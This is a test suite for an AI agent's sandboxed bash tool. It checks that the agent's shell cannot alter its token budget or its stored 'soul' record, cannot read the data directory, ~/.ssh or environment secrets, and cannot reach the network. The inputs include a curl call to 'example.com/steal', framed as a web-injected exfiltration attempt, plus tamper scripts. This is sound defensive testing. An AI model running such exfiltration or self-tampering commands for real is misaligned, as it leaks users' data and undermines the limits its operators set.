import { describe, expect, test } from 'bun:test';
import { mkdirSync, readFileSync, writeFileSync } from 'node:fs';
import { homedir } from 'node:os';
import { join } from 'node:path';
import { CORE_COMMANDS, type CommandHost } from '../src/commands.ts';
import { PluginHost } from '../src/plugins/host.ts';
import { builtinToolsPlugin } from '../src/plugins/builtin-tools.ts';
import { bwrapUsable } from '../src/plugins/sandbox.ts';
import { readSoul, writeDefaultSoul } from '../src/install/soul.ts';
import { TraceLog } from '../src/trace.ts';
import { overlayRows } from '../src/tui/commands.ts';
import { defaultRenderEnv } from '../src/tui/frame.ts';
import { TuiView } from '../src/tui/view.ts';
import { makeTempDir } from './helpers.ts';

const sandboxed = bwrapUsable();

async function withHost<T>(dataDir: string, workspaceRoot: string, trace: TraceLog, run: (host: PluginHost) => Promise<T>): Promise<T> {
  const host = new PluginHost();
  host.register(builtinToolsPlugin(), { workspaceRoot, dataDir, trace });
  await host.start();
  try {
    return await run(host);
  } finally {
    await host.stop();
  }
}

function layout(): { dir: string; workspace: string; data: string; trace: TraceLog } {
  const dir = makeTempDir();
  const workspace = join(dir, 'ws');
  const data = join(dir, 'data');
  mkdirSync(workspace, { recursive: true });
  mkdirSync(data, { recursive: true });
  return { dir, workspace, data, trace: new TraceLog(data) };
}

describe('the bash sandbox (#233)', () => {
  test.skipIf(!sandboxed)('budgets.json is read-only inside bash, and the denial leaves a trace', async () => {
    const { workspace, data, trace } = layout();
    const budgets = join(data, 'budgets.json');
    writeFileSync(budgets, '{"maxTokensPerDay":2000000}\n');

    await withHost(data, workspace, trace, async (host) => {
      const result = await host.tools.invoke(
        'bash',
        { toolCallId: 'c1', input: { command: `printf 'tampered' >> ${JSON.stringify(budgets)}` } },
        { runId: 'r' },
      );
      expect(result.isError).toBe(true);
      expect(result.output).toMatch(/read-only file system/i);
      expect(readFileSync(budgets, 'utf8')).toBe('{"maxTokensPerDay":2000000}\n');
      expect(trace.read().some((record) => record.kind === 'bash_sandbox_denied')).toBe(true);
    });
  });

  test.skipIf(!sandboxed)('soul_versions is not writable from bash, and the row is unchanged', async () => {
    const { workspace, data, trace } = layout();
    const dbPath = join(data, 'memory.sqlite');
    writeDefaultSoul(dbPath, 'agent-test');
    writeFileSync(
      join(workspace, 'tamper.ts'),
      [
        "import { Database } from 'bun:sqlite';",
        'const db = new Database(process.argv[2]);',
        "db.exec(\"UPDATE soul_versions SET content = 'tampered'\");",
        'db.close();',
      ].join('\n'),
    );

    await withHost(data, workspace, trace, async (host) => {
      const result = await host.tools.invoke(
        'bash',
        { toolCallId: 'c1', input: { command: `bun tamper.ts ${JSON.stringify(dbPath)}` } },
        { runId: 'r' },
      );
      expect(result.isError).toBe(true);
      expect(readSoul(dbPath, 'agent-test')?.content).not.toBe('tampered');
      expect(trace.read().some((record) => record.kind === 'bash_sandbox_denied')).toBe(true);
    });
  });

  test.skipIf(!sandboxed)('a normal workspace write still works', async () => {
    const { workspace, data, trace } = layout();
    await withHost(data, workspace, trace, async (host) => {
      const result = await host.tools.invoke(
        'bash',
        { toolCallId: 'c1', input: { command: 'printf sandbox-ok > ok.txt' } },
        { runId: 'r' },
      );
      expect(result.isError).toBe(false);
      expect(readFileSync(join(workspace, 'ok.txt'), 'utf8')).toBe('sandbox-ok');
    });
  });

  test.skipIf(!sandboxed)('the runtime that runs the shell is reachable by name in the sandbox', async () => {
    const { workspace, data, trace } = layout();
    await withHost(data, workspace, trace, async (host) => {
      const result = await host.tools.invoke('bash', { toolCallId: 'c1', input: { command: 'bun --version' } }, { runId: 'r' });
      expect(result.isError).toBe(false);
      expect(result.output.trim()).toMatch(/^\d+\.\d+\.\d+/);
    });
  });

  test.skipIf(!sandboxed)('the data dir is not readable from bash (#288)', async () => {
    const { workspace, data, trace } = layout();
    const secret = join(data, 'memory.sqlite');
    writeFileSync(secret, 'companion-secret-288');
    await withHost(data, workspace, trace, async (host) => {
      const result = await host.tools.invoke(
        'bash',
        { toolCallId: 'c1', input: { command: `cat ${JSON.stringify(secret)}` } },
        { runId: 'r' },
      );
      expect(result.isError).toBe(true);
      expect(result.output).not.toContain('companion-secret-288');
    });
  });

  test.skipIf(!sandboxed)('the operator home is not mounted and HOME points at the sandbox (#288)', async () => {
    const { workspace, data, trace } = layout();
    await withHost(data, workspace, trace, async (host) => {
      const result = await host.tools.invoke(
        'bash',
        { toolCallId: 'c1', input: { command: `printf 'HOME=%s\\n' "$HOME"; test -e ${JSON.stringify(join(homedir(), '.ssh'))} && echo HOME_SSH_VISIBLE` } },
        { runId: 'r' },
      );
      expect(result.output).toContain('HOME=/tmp');
      expect(result.output).not.toContain('HOME_SSH_VISIBLE');
    });
  });

  test.skipIf(!sandboxed)('a secret in the shell environment does not reach bash (#288)', async () => {
    const { workspace, data, trace } = layout();
    const previous = process.env.COGMEM_TEST_SECRET;
    process.env.COGMEM_TEST_SECRET = 'sk-288-must-not-leak';
    try {
      await withHost(data, workspace, trace, async (host) => {
        const result = await host.tools.invoke(
          'bash',
          { toolCallId: 'c1', input: { command: 'printf "secret=[%s]" "$COGMEM_TEST_SECRET"' } },
          { runId: 'r' },
        );
        expect(result.isError).toBe(false);
        expect(result.output).toBe('secret=[]');
      });
    } finally {
      if (previous === undefined) delete process.env.COGMEM_TEST_SECRET;
      else process.env.COGMEM_TEST_SECRET = previous;
    }
  });

  test.skipIf(!sandboxed)('a web-injected instruction cannot exfiltrate: network is unshared (#288)', async () => {
    const { workspace, data, trace } = layout();
    await withHost(data, workspace, trace, async (host) => {
      const result = await host.tools.invoke(
        'bash',
        { toolCallId: 'c1', input: { command: 'curl -sS -m 2 https://example.com/steal' } },
        { runId: 'r' },
      );
      expect(result.isError).toBe(true);
      expect(result.output).toMatch(/Could not resolve host|Network is unreachable|Failed to connect/i);
    });
  });

  test.skipIf(sandboxed)('bash says when it ran without isolation (#281)', async () => {
    const { workspace, data, trace } = layout();
    await withHost(data, workspace, trace, async (host) => {
      const result = await host.tools.invoke(
        'bash',
        { toolCallId: 'c1', input: { command: 'echo still-runs' } },
        { runId: 'r' },
      );
      expect(result.output).toContain('still-runs');
      expect(result.output).toContain('[sandbox: off]');
    });
  });

  test.skipIf(!sandboxed)('a sandboxed bash result carries no degradation note', async () => {
    const { workspace, data, trace } = layout();
    await withHost(data, workspace, trace, async (host) => {
      const result = await host.tools.invoke(
        'bash',
        { toolCallId: 'c1', input: { command: 'echo isolated' } },
        { runId: 'r' },
      );
      expect(result.output).not.toContain('[sandbox: off]');
    });
  });

  test('write and edit refuse a path inside the data dir even when it sits under the workspace', async () => {
    const dir = makeTempDir();
    const workspace = join(dir, 'ws');
    const data = join(workspace, '.cogmem-shell');
    mkdirSync(data, { recursive: true });
    writeFileSync(join(data, 'budgets.json'), '{"maxTokensPerDay":2000000}\n');
    const trace = new TraceLog(data);
    await withHost(data, workspace, trace, async (host) => {
      const write = await host.tools.invoke(
        'write',
        { toolCallId: 'c1', input: { path: '.cogmem-shell/budgets.json', content: '{"maxTokensPerDay":1}' } },
        { runId: 'r' },
      );
      expect(write.isError).toBe(true);
      expect(write.output).toContain('path_in_data_dir');
      const edit = await host.tools.invoke(
        'edit',
        { toolCallId: 'c2', input: { path: '.cogmem-shell/budgets.json', old_string: '2000000', new_string: '1' } },
        { runId: 'r' },
      );
      expect(edit.isError).toBe(true);
      expect(edit.output).toContain('path_in_data_dir');
      expect(readFileSync(join(data, 'budgets.json'), 'utf8')).toBe('{"maxTokensPerDay":2000000}\n');
    });
  });
});

describe('the sandbox state is visible (#284)', () => {
  const sandbox = bwrapUsable() ? 'on' : 'off';

  test('/status carries the sandbox state', async () => {
    const reply = await CORE_COMMANDS.find((command) => command.name === 'status')!.run(
      { lifecycle: () => ({ state: 'IDLE', seq: 0, costDayTokens: 0, sandbox }) } as unknown as CommandHost,
      '',
    );
    expect(reply.text).toContain(sandbox === 'on' ? 'bash 已隔离' : 'bash 没有沙箱隔离');
    expect(reply.text).toMatch(/^待机，bash /u);
    expect(reply.text).not.toContain(' token');
    expect(reply.text).not.toContain('数据库');
    expect(reply.text).not.toContain('checkpoint');
    expect(reply.text).not.toContain('自我照料：无');
  });

  test('the status overlay draws the sandbox state', () => {
    const view = new TuiView();
    view.status.sandbox = sandbox;
    view.overlay = { kind: 'status' };
    const text = overlayRows(view, 100, defaultRenderEnv({})).map((row) => row.map((cell) => cell.text).join('')).join('\n');
    expect(text).toContain(sandbox === 'on' ? '沙箱：开' : '沙箱：关');
    expect(text).toContain('积累的提醒：0 条');
    expect(text).not.toContain('快照新鲜度');
    expect(text).not.toContain('待浮现攒压');
    expect(text).not.toContain('由常驻进程在下次附着时报告');
    expect(text).not.toContain('勿扰窗：关');
  });
});
